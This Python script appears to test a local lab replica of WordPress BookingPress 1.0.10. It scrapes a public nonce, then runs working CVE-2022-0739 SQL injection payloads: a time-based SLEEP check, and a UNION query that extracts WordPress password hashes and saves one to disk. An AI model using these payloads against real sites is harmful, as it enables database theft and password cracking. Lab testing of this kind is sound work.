#!/usr/bin/env python3
"""Live BookingPress 1.0.10 public service, nonce and time-based SQLi test.

Appointment submission and WordPress WAV/iXML XXE are separate unverified
stages. A rejected nonce or response difference alone is not SQLi proof.
"""
import json
from pathlib import Path
import os
import re
import time
import urllib.parse
import urllib.request

base = "http://%s:%s" % (
    os.getenv("METATWO_TEST_HOST", "127.0.0.1"),
    os.getenv("METATWO_HTTP_PORT", "18080"),
)
with urllib.request.urlopen(base + "/events/", timeout=20) as response:
    page = response.read().decode("utf-8", "replace")
if "Startup meeting" not in page or "bookingpress" not in page.lower():
    raise SystemExit("FAIL: public BookingPress service missing")

payload = urllib.parse.urlencode({
    "action": "bookingpress_front_get_category_services",
    "category_id": "1",
}).encode()
request = urllib.request.Request(base + "/wp-admin/admin-ajax.php", data=payload)
with urllib.request.urlopen(request, timeout=20) as response:
    body = response.read().decode("utf-8", "replace")
try:
    result = json.loads(body)
except json.JSONDecodeError as exc:
    raise SystemExit("FAIL: BookingPress AJAX returned non-JSON: " + body[:300]) from exc
if not isinstance(result, dict) or result.get("variant") != "error" or "security reason" not in str(result.get("msg", "")).lower():
    raise SystemExit("FAIL: unexpected unauthenticated BookingPress AJAX response: " + body[:300])
print("PASS: public service renders and missing-nonce AJAX is rejected")
# BookingPress 1.0.10 embeds the nonce in the AJAX action's JavaScript
# object as _wpnonce: '...'. It is not a JSON key or a generic nonce field.
match = re.search(r"""_wpnonce\s*:\s*['"]([a-fA-F0-9]{10})['"]""", page)
if not match:
    raise SystemExit("FAIL: BookingPress AJAX _wpnonce missing from public page")
nonce = match.group(1)

def ajax(total_service):
    payload = urllib.parse.urlencode({
        "action": "bookingpress_front_get_category_services",
        "_wpnonce": nonce,
        "category_id": "1",
        "total_service": total_service,
    }).encode()
    with urllib.request.urlopen(
        urllib.request.Request(base + "/wp-admin/admin-ajax.php", data=payload),
        timeout=20,
    ) as response:
        return response.read().decode("utf-8", "replace")

normal = ajax("1")
if "Startup meeting" not in normal:
    raise SystemExit("FAIL: valid nonce AJAX did not return seeded service: " + normal[:250])
print("PASS: BookingPress public nonce authorizes real service AJAX")

# Use the published CVE-2022-0739 time-based proof. The previous
# UNION-only probe returned [] and was not evidence of non-exploitability.
# Compare repeated control requests with a delayed SQL expression.
def timed_ajax(total_service):
    start = time.monotonic()
    result = ajax(total_service)
    return time.monotonic() - start, result

control_times = [timed_ajax("1")[0] for _ in range(2)]
delay_seconds = 3
injected = "1) AND (SELECT 9578 FROM (SELECT(SLEEP(%d)))metatwo)-- -" % delay_seconds
injection_time, injection_body = timed_ajax(injected)
# A false predicate must not trigger the delay: this rejects a slow server,
# unconditional sleep, or a query parser that ignores the boolean condition.
negative = "1) AND (SELECT 1 WHERE 1=2 AND SLEEP(%d))-- -" % delay_seconds
negative_time, _ = timed_ajax(negative)
baseline = max(control_times + [negative_time])
print("SQLi timing controls: normal_max=%.2fs negative=%.2fs injected=%.2fs" %
      (max(control_times), negative_time, injection_time))
if injection_time - baseline < 2.0:
    raise SystemExit(
        "FAIL: BookingPress time-based SQLi proof absent "
        "(control/negative max %.2fs, injected %.2fs, response %s)" %
        (baseline, injection_time, injection_body[:120])
    )
print("PASS: BookingPress CVE-2022-0739 time-based SQL injection (%.2fs above controls)" %
      (injection_time - baseline))
# Recover the actual restricted WordPress user's PHPass hash through the
# same vulnerable parameter. This proves data extraction, not only timing.
union_payload = "-7502) UNION ALL SELECT user_login,user_pass,3,4,5,6,7,8,9 FROM wp_users-- -"
union_body = ajax(union_payload)
try:
    union_rows = json.loads(union_body)
except json.JSONDecodeError as exc:
    raise SystemExit("FAIL: SQLi UNION response was not JSON: " + union_body[:250]) from exc
if not isinstance(union_rows, list):
    raise SystemExit("FAIL: SQLi UNION response was not a row list: " + union_body[:250])
manager_rows = [
    row for row in union_rows
    if isinstance(row, dict) and row.get("bookingpress_service_id") == "manager"
]
if not manager_rows:
    raise SystemExit("FAIL: SQLi did not expose manager row: " + union_body[:350])
manager_hash = str(manager_rows[0].get("bookingpress_category_id", ""))
if not manager_hash.startswith("$P$"):
    raise SystemExit("FAIL: extracted manager value is not a WordPress PHPass hash")
hash_path = Path(os.getenv("METATWO_MANAGER_HASH_PATH", "/tmp/metatwo-manager.hash"))
hash_path.write_text(manager_hash + "\n", encoding="ascii")
print("PASS: BookingPress SQLi extracted the manager PHPass hash")

print("NOT TESTED BY THIS SCRIPT: appointment submission and WAV/iXML XXE are separate E2E stages")
